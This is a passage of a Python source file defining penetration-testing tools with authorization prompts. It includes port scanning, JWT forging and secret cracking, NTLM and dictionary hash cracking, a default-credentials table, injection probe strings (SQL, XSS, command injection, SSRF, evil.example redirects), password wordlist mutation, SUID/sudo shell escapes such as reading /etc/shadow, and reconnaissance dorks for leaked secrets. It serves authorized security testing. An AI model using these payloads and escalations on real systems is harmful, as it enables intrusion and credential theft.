    if juicy:
        out.append(f"! Worth checking whether these still answer ({len(juicy)})\n" + "\n".join(f"  {x[:160]}" for x in juicy[:100]))
    return "\n\n".join(out)

@tool("rustscan", "sprint", "Fast port sweep", "security", "All 65535 TCP ports of a host in seconds with RustScan; hand the open ones to sonar (nmap) for versions",
      line("target", "Host or IP"), choice("speed", "Speed", "normal (1500 at once)", "gentle (500 at once)", "fast (4500 at once)"), choice(*PERMISSION), network=True)
def rustscan_scan(target, speed, allowed):
    _allowed(allowed)
    t = _host(target)
    batch = {"normal": "1500", "gentle": "500", "fast": "4500"}[speed.split()[0]]
    raw = call("rustscan", ["-a", t, "--ulimit", "5000", "-b", batch, "-t", "1500", "-g", "--no-config"], timeout=600)
    ports = sorted({int(p) for m in re.finditer(r"->\s*\[([\d,\s]*)\]", raw) for p in m[1].split(",") if p.strip()})
    if not ports:
        return f"No open TCP ports found on {t} (or a firewall drops everything)"
    return (f"{len(ports)} open TCP port{'s' * (len(ports) != 1)} on {t}\n\n" + ", ".join(map(str, ports)) +
            f"\n\nVersions: open sonar (nmap), or run nmap -sV -p {','.join(map(str, ports))} {t}")


HASH_SIGS = [
    (re.compile(r"^\$2[aby]\$\d\d\$[./A-Za-z0-9]{53}$"), "bcrypt", "3200"),
    (re.compile(r"^\$6\$"), "sha512crypt (Linux shadow)", "1800"),
    (re.compile(r"^\$5\$"), "sha256crypt (Linux shadow)", "7400"),
    (re.compile(r"^\$1\$"), "md5crypt", "500"),
    (re.compile(r"^\$apr1\$"), "Apache apr1-md5", "1600"),
    (re.compile(r"^\$y\$"), "yescrypt (Linux shadow)", "—"),
    (re.compile(r"^\$argon2(id|i|d)\$"), "Argon2", "—"),
    (re.compile(r"^\{SSHA\}[A-Za-z0-9+/=]+$"), "LDAP SSHA", "111"),
    (re.compile(r"^\*[0-9A-F]{40}$"), "MySQL 4.1+ (SHA1 of SHA1)", "300"),
    (re.compile(r"^[0-9a-f]{16}$"), "possible MySQL323 / LM half / CRC", "200 / 3000"),
]
HEX_LEN = {32: ("MD5, NTLM or MD4", "0 (MD5) / 1000 (NTLM)"), 40: ("SHA-1", "100"), 56: ("SHA-224", "1300"),
           64: ("SHA-256", "1400"), 96: ("SHA-384", "10800"), 128: ("SHA-512", "1700")}


@tool("hashcat-mode", "profiler", "Hashcat mode", "security",
      "Identify a hash from its shape and length and give the hashcat -m mode to crack it (your own hashes only); pairs with the encoding hash-id tool",
      text("data", "Hashes, one per line"))
def hash_id(data):
    rows = []
    for raw in required(data, "hashes").splitlines():
        h = raw.strip()
        if not h:
            continue
        hits = [(name, mode) for rx, name, mode in HASH_SIGS if rx.match(h)]
        if not hits and re.fullmatch(r"[0-9a-fA-F]+", h) and len(h) in HEX_LEN:
            hits = [HEX_LEN[len(h)]]
        if not hits:
            if re.fullmatch(r"[A-Za-z0-9+/]{20,}={0,2}", h):
                hits = [("Base64 blob, not a bare hash", "—")]
            else:
                hits = [(f"unknown ({len(h)} chars)", "—")]
        rows.append((h[:40] + ("…" if len(h) > 40 else ""), hits[0][0], hits[0][1]))
    if not rows:
        raise ToolError("No hashes given")
    note = "Length alone cannot tell MD5 from NTLM: the context (Windows vs web) decides. Crack only hashes you are allowed to."
    return table(rows, ("hash", "likely type", "hashcat -m")) + "\n\n" + note


def _b64url(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


@tool("jwt-audit", "forgery", "JWT weaknesses", "security",
      "Check a JSON Web Token for the classic problems: alg none, HMAC/RSA confusion, no expiry, already expired, and sensitive data in the payload",
      text("data", "A JWT (header.payload.signature)"), choice(*PERMISSION))
def jwt_audit(data, allowed):
    _allowed(allowed)
    import time as _t
    t = required(data, "token").strip()
    parts = t.split(".")
    if len(parts) not in (2, 3):
        raise ToolError("A JWT has two or three dot-separated parts")
    try:
        header = json.loads(_b64url(parts[0]))
        payload = json.loads(_b64url(parts[1]))
    except (ValueError, json.JSONDecodeError):
        raise ToolError("The header or payload is not valid Base64url JSON") from None
    alg = str(header.get("alg", "")).lower()
    issues, info = [], [("algorithm", header.get("alg", "?")), ("signature", "present" if len(parts) == 3 and parts[2] else "MISSING")]
    if alg in ("none", ""):
        issues.append("✗ alg is 'none': a server that trusts it accepts forged tokens with no signature")
    if alg.startswith("hs"):
        issues.append("! HMAC (HS*): the secret both signs and verifies. If the server also accepts RS*, an attacker can sign with the public key (alg confusion)")
    if len(parts) == 3 and not parts[2]:
        issues.append("✗ empty signature")
    now = int(_t.time())
    if "exp" not in payload:
        issues.append("! no exp claim: the token never expires")
    elif isinstance(payload["exp"], (int, float)):
        info.append(("expires", _t.strftime("%Y-%m-%d %H:%M UTC", _t.gmtime(payload["exp"]))))
        if payload["exp"] < now:
            issues.append(f"token expired {(now - int(payload['exp'])) // 3600} h ago")
    if "alg" in header and header.get("kid"):
        info.append(("kid", str(header["kid"])[:40] + " (test for path/SQL injection in key lookup)"))
    sensitive = [k for k in payload if re.search(r"pass|secret|ssn|card|token|key", k, re.I)]
    if sensitive:
        issues.append(f"! payload carries sensitive-looking claims: {', '.join(sensitive)} (a JWT is signed, not encrypted — anyone can read it)")
    body = table(info) + "\n\nClaims: " + ", ".join(sorted(payload)) + "\n\n"
    return body + ("\n".join(issues) if issues else "✓ No obvious problems, but the signature was not verified")


def _md4(msg: bytes) -> str:
    import struct as _s
    h = [0x67452301, 0xefcdab89, 0x98badcfe, 0x10325476]
    msg = bytearray(msg)
    ml = (8 * len(msg)) & 0xffffffffffffffff
    msg.append(0x80)
    while len(msg) % 64 != 56:
        msg.append(0)
    msg += _s.pack("<Q", ml)

    def lr(x, n):
        x &= 0xffffffff
        return ((x << n) | (x >> (32 - n))) & 0xffffffff
    for off in range(0, len(msg), 64):
        X = list(_s.unpack("<16I", msg[off:off + 64]))
        a, b, c, d = h
        for i in [0, 4, 8, 12]:
            a = lr(a + ((b & c) | (~b & d)) + X[i], 3); d = lr(d + ((a & b) | (~a & c)) + X[i + 1], 7)
            c = lr(c + ((d & a) | (~d & b)) + X[i + 2], 11); b = lr(b + ((c & d) | (~c & a)) + X[i + 3], 19)
        for i in [0, 1, 2, 3]:
            a = lr(a + ((b & c) | (b & d) | (c & d)) + X[i] + 0x5a827999, 3)
            d = lr(d + ((a & b) | (a & c) | (b & c)) + X[i + 4] + 0x5a827999, 5)
            c = lr(c + ((d & a) | (d & b) | (a & b)) + X[i + 8] + 0x5a827999, 9)
            b = lr(b + ((c & d) | (c & a) | (d & a)) + X[i + 12] + 0x5a827999, 13)
        for i in [0, 2, 1, 3]:
            a = lr(a + (b ^ c ^ d) + X[i] + 0x6ed9eba1, 3); d = lr(d + (a ^ b ^ c) + X[i + 8] + 0x6ed9eba1, 9)
            c = lr(c + (d ^ a ^ b) + X[i + 4] + 0x6ed9eba1, 11); b = lr(b + (c ^ d ^ a) + X[i + 12] + 0x6ed9eba1, 15)
        h = [(h[0] + a) & 0xffffffff, (h[1] + b) & 0xffffffff, (h[2] + c) & 0xffffffff, (h[3] + d) & 0xffffffff]
    return _s.pack("<4I", *h).hex()


@tool("ntlm", "siphon", "NTLM hash", "security",
      "The NTLM hash Windows stores for a password, to compare against a dump or test pass-the-hash on your own accounts",
      text("data", "Passwords, one per line"), choice(*PERMISSION))
def ntlm(data, allowed):
    _allowed(allowed)
    rows = [(pw, _md4(pw.encode("utf-16-le"))) for pw in required(data, "passwords").splitlines() if pw]
    if not rows:
        raise ToolError("No passwords given")
    return table(rows, ("password", "NTLM")) + "\n\nFeed these to hashcat -m 1000, or use the hash directly for pass-the-hash on systems you control."


RATES = {"online (throttled), 100/s": 100, "bcrypt on a GPU, 20000/s": 20_000,
         "sha256 on a GPU, 10 billion/s": 1e10, "MD5/NTLM on a GPU, 100 billion/s": 1e11}


def _human_time(sec: float) -> str:
    if sec < 1:
        return "instant"
    for unit, n in (("years", 31557600), ("days", 86400), ("hours", 3600), ("minutes", 60)):
        if sec >= n:
            v = sec / n
            return f"{v:.0f} {unit}" if v < 1000 else f"{v:.2e} {unit}"
    return f"{sec:.0f} seconds"


@tool("crack-time", "hourglass", "Password crack time", "security",
      "How long a password would stand up to offline guessing: its character set and length against several attacker speeds (your own passwords)",
      text("data", "Passwords, one per line"), choice(*PERMISSION))
def crack_time(data, allowed):
    _allowed(allowed)
    out = []
    for pw in required(data, "passwords").splitlines():
        if not pw:
            continue
        size = (26 * any(c.islower() for c in pw) + 26 * any(c.isupper() for c in pw) +
                10 * any(c.isdigit() for c in pw) + 33 * any(not c.isalnum() for c in pw))
        size = size or 1
        combos = size ** len(pw)
        rows = [(name, _human_time(combos / 2 / rate)) for name, rate in RATES.items()]
        out.append(f"{pw}  ({len(pw)} chars, {size}-symbol alphabet, 2^{combos.bit_length()} keyspace)\n" + table(rows, ("attacker", "average time")))
    if not out:
        raise ToolError("No passwords given")
    return ("\n\n".join(out) + "\n\nThis assumes brute force. A password that is a real word, a name or a known leak falls in seconds whatever its length.")


DEFAULT_CREDS = {
    "router/generic": [("admin", "admin"), ("admin", "password"), ("admin", "")],
    "tp-link": [("admin", "admin")], "netgear": [("admin", "password")], "d-link": [("admin", "")],
    "cisco": [("cisco", "cisco"), ("admin", "admin")], "mikrotik": [("admin", "")],
    "ubiquiti": [("ubnt", "ubnt")], "zyxel": [("admin", "1234")],
    "mysql": [("root", "")], "postgres": [("postgres", "postgres")], "mongodb": [("", "")],
    "redis": [("", "")], "elasticsearch": [("elastic", "changeme")], "jenkins": [("admin", "admin")],
    "tomcat": [("tomcat", "tomcat"), ("admin", "admin")], "grafana": [("admin", "admin")],
    "pihole": [("", "admin")], "raspberry pi": [("pi", "raspberry")], "kali": [("kali", "kali")],
    "oracle": [("system", "manager"), ("scott", "tiger")], "weblogic": [("weblogic", "welcome1")],
    "nas/synology": [("admin", "")], "hikvision": [("admin", "12345")], "dahua": [("admin", "admin")],
    "axis camera": [("root", "pass")], "printer/hp": [("admin", "")], "esxi/vmware": [("root", "")],
    "portainer": [("admin", "")], "proxmox": [("root", "")], "windows": [("Administrator", "")],
}


@tool("default-creds", "masterkey", "Default credentials", "security",
      "Look up the factory default username and password for a device or service, to check your own gear has been changed",
      line("product", "Product or vendor, e.g. tp-link, mysql, jenkins", ""))
def default_creds(product):
    q = required(product, "product").lower().strip()
    hits = {k: v for k, v in DEFAULT_CREDS.items() if q in k or k in q}
    if not hits:
        close = [k for k in DEFAULT_CREDS if any(w in k for w in q.split())]
        if not close:
            return f"No defaults on file for '{product}'. Known: " + ", ".join(sorted(DEFAULT_CREDS))
        hits = {k: DEFAULT_CREDS[k] for k in close}
    rows = [(prod, u or "(blank)", p or "(blank)") for prod, creds in hits.items() for u, p in creds]
    return table(rows, ("product", "user", "password")) + "\n\nIf any of these still work on your device, change them now."


CVSS_W = {"AV": {"N": 0.85, "A": 0.62, "L": 0.55, "P": 0.2}, "AC": {"L": 0.77, "H": 0.44},
          "UI": {"N": 0.85, "R": 0.62}, "C": {"N": 0, "L": 0.22, "H": 0.56},
          "I": {"N": 0, "L": 0.22, "H": 0.56}, "A": {"N": 0, "L": 0.22, "H": 0.56}}


def _roundup(x: float) -> float:
    return math.ceil(x * 10) / 10


@tool("cvss", "tribunal", "CVSS score", "security",
      "Turn a CVSS 3.1 vector string into a base score and severity rating",
      line("vector", "Vector, e.g. CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"))
def cvss(vector):
    v = required(vector, "vector").strip().upper()
    m = dict(p.split(":") for p in v.split("/") if ":" in p and p.split(":")[0] != "CVSS")
    need = ["AV", "AC", "PR", "UI", "S", "C", "I", "A"]
    if any(k not in m for k in need):
        raise ToolError("Missing metrics. Need AV, AC, PR, UI, S, C, I, A (copy the whole vector)")
    try:
        scope_c = m["S"] == "C"
        pr = {"N": 0.85, "L": 0.68 if scope_c else 0.62, "H": 0.5 if scope_c else 0.27}[m["PR"]]
        isc_base = 1 - (1 - CVSS_W["C"][m["C"]]) * (1 - CVSS_W["I"][m["I"]]) * (1 - CVSS_W["A"][m["A"]])
        impact = 7.52 * (isc_base - 0.029) - 3.25 * (isc_base - 0.02) ** 15 if scope_c else 6.42 * isc_base
        expl = 8.22 * CVSS_W["AV"][m["AV"]] * CVSS_W["AC"][m["AC"]] * pr * CVSS_W["UI"][m["UI"]]
    except KeyError as e:
        raise ToolError(f"Unknown metric value: {e}") from None
    score = 0.0 if impact <= 0 else _roundup(min((1.08 if scope_c else 1) * (impact + expl), 10))
    rating = ("None" if score == 0 else "Low" if score < 4 else "Medium" if score < 7 else "High" if score < 9 else "Critical")
    rows = [("base score", f"{score}"), ("severity", rating), ("exploitability", f"{expl:.1f}"), ("impact", f"{impact:.1f}"),
            ("scope", "changed" if scope_c else "unchanged")]
    return table(rows)


@tool("secret-scan", "bloodhound", "Secrets in text", "security",
      "Scan any pasted text, config or log for API keys, tokens, private keys and passwords — not just git history",
      text("data", "Text to scan"))
def secret_scan(data):
    t = required(data, "text")
    hits = []
    for rx, label in SECRETS:
        for m in rx.finditer(t):
            ln = t[:m.start()].count("\n") + 1
            frag = m.group(0)
            hits.append((ln, label, frag[:12] + "…" if len(frag) > 12 else frag))
    for m in re.finditer(r"(?<![A-Za-z0-9+/])[A-Za-z0-9+/]{40,}={0,2}(?![A-Za-z0-9+/])", t):
        blob = m.group(0)
        probs = Counter(blob)
        entropy = -sum(c / len(blob) * math.log2(c / len(blob)) for c in probs.values())
        if entropy > 4.5:
            hits.append((t[:m.start()].count("\n") + 1, f"high-entropy blob ({entropy:.1f} bits)", blob[:12] + "…"))
    if not hits:
        return "No secrets found. That is not a guarantee: free-text passwords and custom tokens can slip through."
    hits.sort()
    return f"{len(hits)} possible secrets\n\n" + table(hits, ("line", "kind", "starts with"))


SUSPICIOUS_TLD = {"zip", "mov", "xyz", "top", "tk", "ml", "ga", "cf", "gq", "work", "click", "link", "country", "kim", "loan"}


@tool("url-risk", "lure", "Phishing URL check", "security",
      "Score a URL for phishing tricks: a look-alike domain in a long host, an @ in the URL, an IP address, punycode, many subdomains and risky top-level domains",
      text("data", "URLs, one per line"))
def url_risk(data):
    from urllib.parse import urlsplit
    out = []
    for raw in required(data, "URLs").splitlines():
        u = raw.strip()
        if not u:
            continue
        full = u if "://" in u else "http://" + u
        sp = urlsplit(full)
        host = sp.hostname or ""
        flags = []
        if "@" in sp.netloc:
            flags.append("has @ before the host: the real host is after the @, the rest is a decoy")
        try:
            import ipaddress as _ip
            _ip.ip_address(host)
            flags.append("the host is a bare IP address, not a name")
        except ValueError:
            pass
        if host.startswith("xn--") or "xn--" in host:
            flags.append("punycode in the host: may imitate another name with look-alike letters")
        labels = host.split(".")
        if len(labels) >= 5:
            flags.append(f"{len(labels)} labels deep: a trusted name may be buried in a subdomain")
        tld = labels[-1].lower() if labels else ""
        if tld in SUSPICIOUS_TLD:
            flags.append(f".{tld} is a cheap TLD often used for abuse")
        if re.search(r"%[0-9a-fA-F]{2}", u) and u.count("%") > 3:
            flags.append("heavily percent-encoded: can hide the real destination")
        if re.search(r"(login|verify|secure|account|update|bank|wallet|confirm)", u, re.I) and tld in SUSPICIOUS_TLD:
            flags.append("login/verify wording on a throwaway domain")
        if not host.isascii():
            flags.append("non-ASCII letters in the host (possible homoglyph attack)")
        level = "high" if len(flags) >= 2 else "watch" if flags else "clean"
        out.append(f"[{level}] {u}\n" + ("\n".join(f"  ! {x}" for x in flags) if flags else "  nothing obvious, but that is not proof it is safe"))
    if not out:
        raise ToolError("No URLs given")
    return "\n\n".join(out)


PAYLOADS = {
    "sql injection": ["'", "' OR '1'='1", "' OR 1=1-- -", "\" OR \"\"=\"", "1' ORDER BY 10-- -",
                      "' UNION SELECT NULL-- -", "'; WAITFOR DELAY '0:0:5'-- -", "admin'-- -", "' AND SLEEP(5)-- -"],
    "xss": ["<script>alert(1)</script>", "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>", "javascript:alert(1)", "'\"><svg/onload=alert(1)>", "<body onload=alert(1)>"],
    "path traversal": ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//etc/passwd",
                       "..\\..\\..\\windows\\win.ini", "/etc/passwd%00", "php://filter/convert.base64-encode/resource=index.php"],
    "command injection": ["; id", "| id", "&& id", "`id`", "$(id)", "; sleep 5", "| ping -c 1 127.0.0.1", "%0a id"],
    "ssti": ["{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{{7*'7'}}", "${{7*7}}", "{{config}}", "{{''.__class__}}"],
    "ssrf": ["http://127.0.0.1/", "http://localhost:80/", "http://169.254.169.254/latest/meta-data/",
             "http://[::1]/", "http://2130706433/", "file:///etc/passwd", "gopher://127.0.0.1:6379/_"],
    "open redirect": ["//evil.example", "/\\evil.example", "https:evil.example", "////evil.example", "/%2f%2fevil.example"],
}


@tool("payloads", "quiver", "Injection test strings", "security",
      "A short cheat sheet of probe strings for the main web injection classes, for testing sites you are authorized to test",
      choice("kind", "Class", *PAYLOADS), choice(*PERMISSION))
def payloads(kind, allowed):
    _allowed(allowed)
    items = PAYLOADS[kind]
    note = {"sql injection": "A 5-second delay or a changed result page means the input reaches the database.",
            "xss": "If the string runs instead of showing as text, the output is not escaped.",
            "path traversal": "Getting file contents back means the path is not confined.",
            "command injection": "A delay or command output means the input reaches a shell.",
            "ssti": "If 7*7 comes back as 49, a template engine is evaluating your input.",
            "ssrf": "A response from an internal address means the server fetches URLs you give it.",
            "open redirect": "Landing on evil.example means the redirect target is not checked."}[kind]
    return f"{kind} — {len(items)} probes\n\n" + "\n".join(items) + "\n\n" + note + "\nUse only against systems you own or are authorized to test."


@tool("wordlist-mutate", "anvil", "Password wordlist mutations", "security",
      "Grow a few base words into a candidate password list the way people actually alter words: capitals, leet, years and common suffixes (authorized cracking only)",
      text("data", "Base words, one per line"), choice("years", "Add years", "none", "recent (2015-2026)"), choice(*PERMISSION))
def wordlist_mutate(data, years, allowed):
    _allowed(allowed)
    words = [w.strip() for w in required(data, "words").splitlines() if w.strip()]
    if not words:
        raise ToolError("No base words given")
    leet = str.maketrans("aAeEiIoOsS", "4433110055")
    suffixes = ["", "1", "12", "123", "1234", "!", "!!", "@", "#", ".", "01", "007"]
    year_list = [str(y) for y in range(2015, 2027)] if years.startswith("recent") else []
    out = []
    for w in words:
        bases = {w, w.lower(), w.upper(), w.capitalize(), w.translate(leet), w.capitalize().translate(leet), w[::-1]}
        for b in bases:
            for suf in suffixes:
                out.append(b + suf)
            for y in year_list:
                out.append(b + y)
                out.append(b + y + "!")
    uniq = list(dict.fromkeys(out))
    head = f"{len(words)} words → {len(uniq)} candidates"
    body = "\n".join(uniq[:600])
    tail = f"\n… and {len(uniq) - 600} more (redirect ego run to a file for the full list)" if len(uniq) > 600 else ""
    return f"{head}\n\n{body}{tail}"


GTFOBINS = {
    "find": r"find . -exec /bin/sh \; -quit   (runs a shell as the owner)",
    "vim": "vim -c ':!/bin/sh'   or :py3 import os;os.execl('/bin/sh','sh','-pc','reset; exec sh')",
    "nmap": "nmap --interactive then !sh   (old nmap), or --script with os.execute",
    "less": "less /etc/profile then !/bin/sh",
    "more": "more /etc/profile then !/bin/sh",
    "awk": "awk 'BEGIN {system(\"/bin/sh\")}'",
    "tar": "tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "python": "python -c 'import os;os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
    "python3": "python3 -c 'import os;os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
    "perl": "perl -e 'exec \"/bin/sh\";'",
    "ruby": "ruby -e 'exec \"/bin/sh\"'",
    "bash": "bash -p   (keeps the SUID/elevated privileges)",
    "env": "env /bin/sh -p",
    "man": "man man then !/bin/sh",
    "cp": "cp /bin/sh /tmp && ... or overwrite a trusted file",
    "git": "git -p help  then !/bin/sh (pager), or git hook / -c core.pager",
    "sudo": "sudo -l to list what you may run; check for NOPASSWD and abusable binaries",
    "docker": "docker run -v /:/mnt --rm -it alpine chroot /mnt sh  (docker group = root)",
    "systemctl": "systemctl link / cat a malicious unit, or run with ExecStart=/bin/sh",
    "zip": "zip x.zip x -T --unzip-command='sh -c /bin/sh'",
    "tcpdump": "tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/sh.sh  (postrotate command)",
    "nano": "nano then ^R^X with: reset; sh 1>&0 2>&0",
    "scp": "scp -S /tmp/sh.sh x y   (runs the program as the ssh transport)",
    "ftp": "ftp then !/bin/sh",
    "gdb": "gdb -nx -ex '!sh' -ex quit",
    "ldconfig": "point it at a crafted lib directory to load code",
    "wget": "wget --use-askpass=/tmp/sh.sh host   (runs the askpass program)",
    "curl": "curl file:///etc/shadow   (read files), or -o overwrite a trusted file",
}


@tool("gtfobins", "breakout", "SUID/sudo abuse", "security",
      "Known ways to turn a common program into a shell or file read when it runs as root through sudo or the SUID bit — check what your elevator/suid/sudoers tools found",
      line("binary", "Program name, e.g. find, vim, tar", ""))
def gtfobins(binary):
    q = required(binary, "program").lower().strip().split("/")[-1]
    if q in GTFOBINS:
        return f"{q}:\n\n{GTFOBINS[q]}\n\nThis works only if {q} runs as root (sudo {q}, or the SUID bit is set). Full database: gtfobins.github.io"
    close = [b for b in GTFOBINS if q in b or b in q]
    if close:
        return "No exact entry. Similar: " + ", ".join(close) + f"\n\nKnown binaries: {', '.join(sorted(GTFOBINS))}"
    return f"No entry for '{binary}'. Known binaries:\n\n" + ", ".join(sorted(GTFOBINS)) + "\n\nSee gtfobins.github.io for the full list."


@tool("jwt-forge", "counterfeit", "Forge a JWT (alg none)", "security",
      "Rewrite a JWT into the forgeries servers sometimes accept: an unsigned alg:none token and the same claims with a tampered role, to test your own validation",
      text("data", "A JWT"), line("set", "Claim to change, e.g. role=admin", ""), choice(*PERMISSION))
def jwt_forge(data, set, allowed):
    _allowed(allowed)
    t = required(data, "token").strip()
    parts = t.split(".")
    if len(parts) < 2:
        raise ToolError("Give a JWT with at least header.payload")
    try:
        payload = json.loads(_b64url(parts[1]))
    except (ValueError, json.JSONDecodeError):
        raise ToolError("The payload is not valid Base64url JSON") from None
    if set.strip():
        if "=" not in set:
            raise ToolError("Change a claim as key=value, e.g. role=admin")
        k, v = set.split("=", 1)
        payload[k.strip()] = v.strip()

    def b64(obj):
        return base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).rstrip(b"=").decode()
    out = []
    for alg in ("none", "None", "nOnE"):
        out.append(f"alg={alg}:  {b64({'alg': alg, 'typ': 'JWT'})}.{b64(payload)}.")
    return ("Forged tokens (for testing your own validator — a correct server rejects all of these):\n\n" +
            "\n".join(out) + "\n\nIf any is accepted, the server trusts the alg header. Also test HS256 signed with the RS256 public key (alg confusion).")


WEAK_SECRETS = ["secret", "password", "123456", "changeme", "admin", "key", "jwt", "token", "secretkey", "mysecret",
                "supersecret", "s3cr3t", "test", "qwerty", "letmein", "default", "private", "signingkey", "your-256-bit-secret",
                "your_jwt_secret", "jwtsecret", "hmac", "root", "pass", "secret123", "", "null", "undefined"]


@tool("jwt-crack", "picklock", "Crack a weak JWT secret", "security",
      "Try a list of common weak secrets against an HS256/384/512 token to see if it was signed with a guessable key — test your own tokens",
      text("data", "A JWT"), text("wordlist", "Extra secrets to try, one per line (optional)"), choice(*PERMISSION))
def jwt_crack(data, wordlist, allowed):
    _allowed(allowed)
    import hmac as _h
    t = required(data, "token").strip()
    parts = t.split(".")
    if len(parts) != 3:
        raise ToolError("Give a full signed JWT (header.payload.signature)")
    try:
        header = json.loads(_b64url(parts[0]))
    except (ValueError, json.JSONDecodeError):
        raise ToolError("Unreadable header") from None
    alg = str(header.get("alg", "")).upper()
    mod = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}.get(alg)
    if not mod:
        raise ToolError(f"This tool only cracks HMAC tokens (HS256/384/512); this one is {alg or 'unknown'}")
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    want = parts[2]
    candidates = list(dict.fromkeys(WEAK_SECRETS + [w.strip() for w in wordlist.splitlines() if w.strip()]))
    for secret in candidates:
        sig = base64.urlsafe_b64encode(_h.new(secret.encode(), signing_input, mod).digest()).rstrip(b"=").decode()
        if _h.compare_digest(sig, want):
            return f"✗ Secret found: \"{secret}\"\n\nThis token is signed with a guessable key. Replace it with a long random secret (32+ bytes)."
    return f"Tried {len(candidates)} common secrets, none matched. Not proof it is strong — try a bigger wordlist (rockyou) with hashcat -m 16500."


@tool("dorks", "spyglass", "Search dorks", "security",
      "Ready-made Google, Shodan and GitHub search queries to find exposed files, panels and secrets for a domain you are assessing",
      line("domain", "Target domain", "example.com"), choice(*PERMISSION))
def dorks(domain, allowed):
    _allowed(allowed)
    d = required(domain, "domain").strip().lower()
    google = [f'site:{d} ext:sql OR ext:env OR ext:log OR ext:bak', f'site:{d} intitle:"index of"',
              f'site:{d} inurl:admin OR inurl:login', f'site:{d} ext:pdf OR ext:xlsx confidential',
              f'site:pastebin.com "{d}"', f'-site:{d} "{d}" password']
    shodan = [f'hostname:{d}', f'ssl.cert.subject.cn:{d}', f'hostname:{d} http.title:"login"', f'hostname:{d} port:3389,445,22']
    github = [f'"{d}" password', f'"{d}" api_key', f'"{d}" filename:.env', f'org-or-user "{d}" AWS_SECRET']
    return ("Google:\n  " + "\n  ".join(google) + "\n\nShodan:\n  " + "\n  ".join(shodan) +
            "\n\nGitHub code search:\n  " + "\n  ".join(github) + "\n\nFor reconnaissance of systems you are authorized to assess.")


COMMON_PW = """123456 password 123456789 12345678 12345 qwerty abc123 111111 1234567 password1 12345678910
letmein welcome admin monkey dragon master login root toor pass test guest 000000 iloveyou sunshine princess
football 1234 123123 qwerty123 1q2w3e4r superman batman trustno1 hello whatever changeme secret""".split()


@tool("hash-crack", "locksmith", "Crack a hash (dictionary)", "security",
      "Try common passwords against a hash you hold, to prove a weak one — supports MD5, SHA-1, SHA-256, SHA-512 and NTLM. Your own hashes only",
      line("hash", "The hash (hex)"), choice("algo", "Algorithm", "auto", "md5", "sha1", "sha256", "sha512", "ntlm"),
      text("wordlist", "Extra words to try (optional)"), choice(*PERMISSION))
def hash_crack(hash, algo, wordlist, allowed):
    _allowed(allowed)
    h = required(hash, "hash").strip().lower()
    if not re.fullmatch(r"[0-9a-f]+", h):
        raise ToolError("Give the hash as hex")
    length_algo = {32: "md5", 40: "sha1", 64: "sha256", 128: "sha512"}
    if algo == "auto":
        algo = length_algo.get(len(h))
        if not algo:
            raise ToolError(f"Cannot guess the algorithm from {len(h)} hex chars; choose one")
    words = list(dict.fromkeys(COMMON_PW + [w.strip() for w in wordlist.splitlines() if w.strip()]))

    def digest(pw):
        if algo == "ntlm":
            return _md4(pw.encode("utf-16-le"))
        return hashlib.new(algo, pw.encode()).hexdigest()
    for pw in words:
        if digest(pw) == h:
            return f"✗ Cracked: \"{pw}\"\n\nThis is a known weak password. {algo.upper()} of it matches the hash."
    return f"Tried {len(words)} common passwords as {algo.upper()}, no match. Not proof it is strong — run hashcat/john with a real wordlist."


CIPHER_HEX = {
    "0x0000": "TLS_NULL_WITH_NULL_NULL", "0x0005": "TLS_RSA_WITH_RC4_128_SHA", "0x002f": "TLS_RSA_WITH_AES_128_CBC_SHA",
    "0x0035": "TLS_RSA_WITH_AES_256_CBC_SHA", "0x009c": "TLS_RSA_WITH_AES_128_GCM_SHA256",
    "0xc02f": "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256", "0xc030": "TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384",
    "0xc02b": "TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256", "0x1301": "TLS_AES_128_GCM_SHA256", "0x1302": "TLS_AES_256_GCM_SHA384",
    "0x1303": "TLS_CHACHA20_POLY1305_SHA256",
}


@tool("cipher-suite", "parley", "TLS cipher suite", "security",
      "Break down a TLS cipher suite — key exchange, authentication, encryption and MAC — and flag the weak parts (RC4, DES, CBC, MD5, no forward secrecy)",
      line("data", "Cipher name or hex, e.g. TLS_RSA_WITH_RC4_128_SHA or 0x0005"))
def cipher_suite(data):
    s = required(data, "cipher suite").strip()
    if re.fullmatch(r"(0x)?[0-9a-fA-F]{4}", s):
        key = "0x" + s[-4:].lower()
        name = CIPHER_HEX.get(key)
        if not name:
            return f"{key}: not in the built-in table. Paste the full name (e.g. TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256)."
    else:
        name = s.upper()
    u = name.upper()
    kx = "ECDHE" if "ECDHE" in u else "DHE" if "DHE" in u else "ECDH" if "ECDH" in u else "RSA" if "RSA" in u else "?"
    auth = "ECDSA" if "ECDSA" in u else "RSA" if "RSA" in u else "PSK" if "PSK" in u else ("TLS 1.3" if u.startswith("TLS_AES") or "CHACHA20" in u and "WITH" not in u else "?")
    enc = next((e for e in ("AES_256_GCM", "AES_128_GCM", "CHACHA20", "AES_256_CBC", "AES_128_CBC", "3DES", "DES", "RC4", "NULL") if e in u), "?")
    mac = "AEAD" if "GCM" in u or "POLY1305" in u else "SHA384" if "SHA384" in u else "SHA256" if "SHA256" in u else "SHA1" if u.endswith("SHA") else "MD5" if "MD5" in u else "?"
    rows = [("suite", name), ("key exchange", kx), ("authentication", auth), ("encryption", enc), ("integrity", mac)]
    issues = []
    if "RC4" in u:
        issues.append("✗ RC4 is broken")
    if "NULL" in u:
        issues.append("✗ NULL means no encryption")
    if "3DES" in u or re.search(r"\bDES\b", u):
        issues.append("✗ DES/3DES is weak (Sweet32)")
    if "MD5" in u:
        issues.append("✗ MD5 integrity is broken")
    if "CBC" in u:
        issues.append("! CBC mode has a history of padding-oracle and Lucky13 issues; prefer GCM")
    if kx == "RSA":
        issues.append("! RSA key exchange gives no forward secrecy; prefer ECDHE")
    if "EXPORT" in u:
